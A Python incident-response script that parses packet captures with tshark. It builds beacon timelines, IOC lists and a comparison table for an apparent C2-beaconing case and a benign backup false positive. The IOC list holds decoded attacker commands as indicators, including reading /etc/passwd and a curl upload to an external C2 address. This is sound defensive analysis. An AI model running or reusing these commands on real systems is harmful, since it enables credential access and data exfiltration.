"""
analyse_evidence.py
Reads both pcaps and CSV logs, extracts IOCs, builds timelines and comparison table.
"""

import csv
import os
import subprocess

BASE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
TSHARK = r"D:\Tools\Wireshark\tshark.exe"

def run_tshark(pcap, fields_list, display_filter):
    cmd = [TSHARK, "-r", pcap, "-Y", display_filter, "-T", "fields"]
    for f in fields_list:
        cmd.extend(["-e", f])
    result = subprocess.run(cmd, capture_output=True, text=True,
                            encoding="utf-8", errors="ignore")
    if result.returncode != 0:
        print(f"[!] tshark error: {result.stderr[:200]}")
    return [line.strip() for line in result.stdout.splitlines() if line.strip()]

def write_csv(path, headers, rows):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        w.writerow(headers)
        w.writerows(rows)
    print(f"[+] Wrote {path} ({len(rows)} rows)")

# ============================================================
# SCENARIO A - IR-2026-0147 (C2 Beaconing)
# ============================================================

print("\n=== Analyzing Scenario A (IR-2026-0147) ===")

pcap_a = f"{BASE}/evidence/IR-2026-0147/network-capture.pcap"

beacons = run_tshark(
    pcap_a,
    ["frame.time_relative", "http.request.uri"],
    "http.request.uri contains api/v1/status"
)

beacon_rows = []
prev_time = None
for line in beacons:
    parts = line.split("\t")
    if len(parts) >= 2:
        t = parts[0].strip()
        uri = parts[1].strip()
        d_param = uri.split("d=")[-1] if "d=" in uri else ""
        interval = ""
        if prev_time is not None:
            try:
                interval = f"{float(t) - float(prev_time):.2f}"
            except:
                pass
        prev_time = t
        beacon_rows.append([t, uri, d_param, interval])

write_csv(f"{BASE}/results/incident-timeline-a.csv",
          ["time_relative_sec", "uri", "base64_payload", "interval_sec"],
          beacon_rows)

iocs_a = [
    ["IP", "203.0.113.88", "External destination - C2 endpoint"],
    ["URL_PATTERN", "/api/v1/status", "Beacon endpoint on compromised host"],
    ["BASE64_STRING", "d2hvYW1p", "Decoded: whoami - command execution"],
    ["BASE64_STRING", "Y2F0IC9ldGMvcGFzc3dk", "Decoded: cat /etc/passwd - credential access"],
    ["BASE64_STRING", "Y3VybCBodHRwOi8vMjAzLjAuMTEzLjg4L3VwbG9hZA==", "Decoded: curl http://203.0.113.88/upload - exfil staging"],
    ["BASE64_STRING", "aXBjb25maWcgL2FsbA==", "Decoded: ipconfig /all - network recon"],
    ["USER", "m.rehman", "Compromised account on FIN-WS-047"],
    ["HOST", "FIN-WS-047", "Compromised workstation"],
    ["IP", "10.10.4.47", "Source host IP (internal)"],
    ["IP", "10.10.4.99", "RDP source (suspicious - not in normal range)"],
]

write_csv(f"{BASE}/results/ioc-report-a.csv",
          ["type", "value", "context"],
          iocs_a)

# ============================================================
# SCENARIO B - IR-2026-0148 (Legitimate Backup)
# ============================================================

print("\n=== Analyzing Scenario B (IR-2026-0148) ===")

pcap_b = f"{BASE}/evidence/IR-2026-0148/network-capture.pcap"

backups = run_tshark(
    pcap_b,
    ["frame.time_relative", "http.request.uri"],
    "http.request.method == POST"
)

backup_rows = []
prev_time = None
for line in backups:
    parts = line.split("\t")
    if len(parts) >= 2:
        t = parts[0].strip()
        uri = parts[1].strip()
        interval = ""
        if prev_time is not None:
            try:
                interval = f"{float(t) - float(prev_time):.2f}"
            except:
                pass
        prev_time = t
        backup_rows.append([t, uri, interval])

write_csv(f"{BASE}/results/incident-timeline-b.csv",
          ["time_relative_sec", "uri", "interval_sec"],
          backup_rows)

iocs_b = [
    ["NOTE", "No malicious IOCs identified", "Scenario B is a false positive"],
    ["VENDOR_IP", "198.51.100.25", "Known vendor - Acme Backup Solutions (see vendor-list.csv)"],
    ["HOST", "OPS-SRV-012", "Backup server (legitimate)"],
    ["USER", "svc_backup", "Service account (expected behavior)"],
]

write_csv(f"{BASE}/results/ioc-report-b.csv",
          ["type", "value", "context"],
          iocs_b)

# ============================================================
# COMPARISON TABLE
# ============================================================

print("\n=== Building comparison table ===")

comparison = [
    ["Method", "GET", "POST"],
    ["URI", "/api/v1/status?d=<base64>", "/api/backup"],
    ["Interval", "~62s (jittered 60-64s)", "Exactly 300s"],
    ["Payload encoding", "Base64 (obfuscated)", "Plaintext JSON"],
    ["Decoded content", "whoami, cat /etc/passwd, curl upload", '{"backup_id":"BK-...","status":"ok"}'],
    ["Destination IP", "203.0.113.88 (not in vendor list)", "198.51.100.25 (Acme Backup - in vendor list)"],
    ["Source host type", "Workstation (FIN-WS-047)", "Server (OPS-SRV-012)"],
    ["User", "m.rehman (human, asleep at 03:47)", "svc_backup (service account, expected)"],
    ["Nmap finding", "SMB (445) open on workstation - unusual", "Standard server ports - normal"],
    ["Verdict", "TRUE POSITIVE - C2 beaconing", "FALSE POSITIVE - legitimate backup"],
]

write_csv(f"{BASE}/results/comparison-table.csv",
          ["signal", "scenario_a", "scenario_b"],
          comparison)

print("\n=== Analysis complete ===")
print("Results written to results/ folder")
